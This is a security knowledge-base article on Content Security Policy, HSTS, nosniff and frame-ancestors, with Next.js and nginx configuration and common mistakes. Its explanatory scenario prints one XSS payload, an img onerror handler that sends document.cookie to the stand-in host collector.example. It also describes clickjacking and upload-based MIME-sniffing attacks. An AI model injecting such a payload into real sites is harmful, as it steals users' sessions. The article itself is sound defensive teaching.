---
id: web/security-headers-csp
title: Security headers and Content Security Policy
updated: 2026-08-14
confidence: stable
sources:
  - title: "MDN — Content-Security-Policy (CSP) header reference"
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy
    checked: 2026-08-14
  - title: "OWASP Secure Headers Project"
    url: https://owasp.org/www-project-secure-headers/
    checked: 2026-08-14
  - title: "W3C — Content Security Policy Level 3 (Working Draft)"
    url: https://www.w3.org/TR/CSP3/
    checked: 2026-08-14
  - title: "RFC 6797 — HTTP Strict Transport Security (HSTS), November 2012"
    url: https://www.rfc-editor.org/rfc/rfc6797
    checked: 2026-08-14
---

## Short answer

A web application sends four headers together: a strict `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, and a `frame-ancestors` directive that disables framing. The version of CSP that actually works is **nonce- or hash-based**; a `script-src` containing `'unsafe-inline'` provides no protection against XSS. The presence of such a CSP is more dangerous than its absence — because it gets ticked off on a checklist and nobody ever looks again.

## Why it matters

A concrete scenario: a product page has user comments. The comment text is stored on the server and rendered into the page with `dangerouslySetInnerHTML`; escaping was skipped somewhere.

The attacker leaves this comment:

```html
<img src=x onerror="fetch('https://collector.example/c?d='+encodeURIComponent(document.cookie))">
```

Every user who opens the page runs this code in their browser, **with their own session**. What happens next depends on the state of the CSP:

- **No CSP:** the code runs. If the cookie is `HttpOnly` it cannot be read directly, but the attacker can now make requests on the user's behalf — change the password, change the email address, transfer money. There is no need to steal the cookie; the browser attaches it to every request anyway.
- **CSP present but `script-src 'self' 'unsafe-inline'`:** the code still runs. `'unsafe-inline'` means exactly "allow inline scripts and event handlers"; `onerror` is an inline event handler. This policy does not stop XSS, it merely restricts externally sourced `<script src>` tags — which the attacker does not need.
- **Nonce-based CSP (`script-src 'nonce-…' 'strict-dynamic'`):** the injected script has no nonce, and an inline handler cannot receive one anyway; the browser does not execute the code and writes a violation to the console. The vulnerability is still there, but it cannot be exploited.

The scenario for a missing `frame-ancestors` is different: the attacker opens your "Cancel subscription" screen inside an invisible `<iframe>` on their own page, puts a "Claim your prize" button on top of it, and routes the user's click through to your button (clickjacking). The user really was in their own session and really did press that button.

The scenario for a missing `nosniff` comes from file uploads and weaponizes a helpful browser behaviour. Browsers may distrust the `Content-Type` the server declares and instead **guess** the type by looking at the first bytes of the content (MIME sniffing); that behaviour exists for compatibility with old servers that send the wrong type information.

The scenario runs like this: the application lets users upload profile photos and serves the uploaded files from `https://site.example/uploads/…` — from the **same origin** as the main application. The attacker uploads a file that begins with a valid image header but carries JavaScript inside (or the server sends the type as `application/octet-stream` or `text/plain`, or does not send it at all).

1. The attacker sends the victim the link `https://site.example/uploads/a1b2.jpg`. The address is your own site's address; to the user it looks trustworthy.
2. Without `X-Content-Type-Options: nosniff` the browser looks at the content, interprets it as script or HTML, and **executes it**.
3. Because the code runs on the `site.example` origin, it reaches that origin's cookies, its `localStorage` and its APIs. In other words, the file upload feature has turned into stored XSS — without a single vulnerability in any of the application's HTML templates.
4. When `nosniff` is sent, the browser must respect the declared type: a file served as `image/jpeg` cannot be executed as script, and `text/plain` cannot be interpreted as HTML. The same header also prevents type mismatches for resources loaded via `script` and `style` tags.

With HSTS missing, the first request is what decides: when the user types `bank.example` into the address bar the browser tries `http://` first; an attacker in the middle (public Wi-Fi) intercepts that first request and prevents the upgrade to HTTPS (SSL stripping). HSTS makes the browser say "never connect to this domain over plain HTTP again".

## Correct configuration

For static headers, `next.config.js`:

```js
const securityHeaders = [
  { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains; preload' },
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
];

module.exports = {
  async headers() {
    return [{ source: '/:path*', headers: securityHeaders }];
  },
};
```

The CSP itself must be generated **per request**, because the nonce has to differ on every response — `middleware.ts`:

```ts
import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';

export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');

  const csp = [
    `default-src 'self'`,
    // When `'strict-dynamic'` is present the browser IGNORES `'self'` and every
    // host list; trust comes only from the nonce and from what the nonced script
    // itself loads. `'self'` here is only a fallback for older browsers that do
    // not support `'strict-dynamic'`.
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    `img-src 'self' data: https:`,
    `connect-src 'self'`,
    `object-src 'none'`,
    `base-uri 'self'`,
    `form-action 'self'`,
    `frame-ancestors 'none'`,
    `upgrade-insecure-requests`,
  ].join('; ');

  const headers = new Headers(request.headers);
  headers.set('x-nonce', nonce);

  const response = NextResponse.next({ request: { headers } });
  response.headers.set('Content-Security-Policy', csp);
  return response;
}

export const config = { matcher: ['/((?!_next/static|_next/image|favicon.ico).*)'] };
```

On the page side the nonce is passed to the script tag:

```tsx
import { headers } from 'next/headers';

export default async function Layout({ children }: { children: React.ReactNode }) {
  const nonce = (await headers()).get('x-nonce') ?? '';
  return (
    <html lang="en">
      <body>
        {children}
        <script nonce={nonce} src="/analytics.js" />
      </body>
    </html>
  );
}
```

The same static headers in an nginx setup:

```nginx
add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Content-Security-Policy "default-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; upgrade-insecure-requests" always;
```

## Common mistakes

- **A fixed nonce.** A `'nonce-abc123'` written into configuration is not a nonce. The attacker reads the value from the page source and adds the same nonce to the script they inject; the policy is entirely neutralized. The nonce must be regenerated cryptographically on every response.
- **Writing a nonce and `'unsafe-inline'` side by side.** Under CSP Level 3, when a nonce or hash is present the browser **ignores** `'unsafe-inline'` — this is a deliberate backwards-compatibility mechanism for older browsers. The problem comes from the other direction: a team unaware of this behaviour says "we already have a nonce, leave `'unsafe-inline'` in too", and when they accidentally remove the nonce they do not notice that the policy has silently collapsed.
- **Assuming that the `'self'` or host list written next to `'strict-dynamic'` still works.** Just as `'unsafe-inline'` is ignored in the presence of a nonce, `'strict-dynamic'` in supporting browsers **ignores** `'self'`, scheme sources such as `https:`, and all host lists. The expectation "we added our CDN to `script-src`, so it will load now" therefore silently comes to nothing; the correct route is to load that source through a script that carries the nonce.
- **Skipping `X-Content-Type-Options: nosniff` because it looks like "old browser compatibility".** This header is an effective protection in current browsers, and in applications that serve user uploads from their own origin it is the single line that prevents stored XSS. In applications serving uploads, `nosniff` should be used together with `Content-Disposition: attachment` and, where possible, a separate origin (a different domain).
- **Mistaking the `Content-Security-Policy-Report-Only` header for an enforcing one.** This header blocks nothing; it only reports violations. It is the right tool for a transition period, but used as a permanent configuration it provides zero protection.
- **Treating `X-Frame-Options` as sufficient.** `X-Frame-Options` is non-standard and its `ALLOW-FROM` value is unsupported in modern browsers. `frame-ancestors` is the directive that replaces it; in browsers supporting CSP, `frame-ancestors` overrides `X-Frame-Options`. Sending both is a reasonable transition strategy, but sending only `X-Frame-Options` is an incomplete configuration.
- **Adding `includeSubDomains` before every subdomain serves HTTPS.** The directive covers all subdomains; if an `old-panel.example.com` is still serving over plain HTTP, that subdomain becomes unreachable in browsers for the duration of `max-age`.
- **Setting up CSP with a `<meta>` tag and considering it done.** `<meta http-equiv="Content-Security-Policy">` works, but the `frame-ancestors`, `report-uri` and sandbox directives are **ignored** in a meta tag; and the policy is not in effect until the HTML parser reaches the meta tag.

## Limits

These headers not appearing in source code does not mean they are not being sent. Cloudflare, Vercel, Netlify, a reverse proxy (nginx/Traefik), an API gateway or a WAF can add the headers without touching the application code at all. So for a "there is no `headers()` in the repository" finding, this holds: **absence of evidence is not evidence of absence**; the definitive answer comes only from running `curl -I` against a live deployment. A static scanner cannot see this, and the rules in this section carry that uncertainty.

Likewise, CSP limits the *consequence* of XSS; it does not remove the *cause*. The injection itself is still there: output escaping, template safety and input validation cannot be replaced by CSP. A team that treats CSP as its only layer of defence finds no protection at all when a third-party script loaded via `strict-dynamic` is compromised.

Finally, `preload`: getting onto the HSTS preload list is a commitment embedded into browsers that **takes months to undo**. Once the domain is on the list, neither it nor its subdomains can be opened over plain HTTP in any browser; a subdomain whose certificate has expired simply becomes unreachable. The `preload` directive should be added only if it is certain that the domain will stay on HTTPS permanently.

## Sources

- **MDN — Content-Security-Policy (CSP) header reference** — the directive list, nonce/hash syntax and browser behaviours. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy> (checked: 2026-08-14)
- **OWASP Secure Headers Project** — the recommended set of headers and their values. <https://owasp.org/www-project-secure-headers/> (checked: 2026-08-14)
- **W3C — Content Security Policy Level 3 (Working Draft)** — the normative definition of `'unsafe-inline'` being ignored when a nonce is present, and of `strict-dynamic` behaviour. <https://www.w3.org/TR/CSP3/> (checked: 2026-08-14)
- **RFC 6797 — HTTP Strict Transport Security (HSTS), November 2012** — `max-age`, `includeSubDomains` and the first-request problem of HSTS. <https://www.rfc-editor.org/rfc/rfc6797> (checked: 2026-08-14)
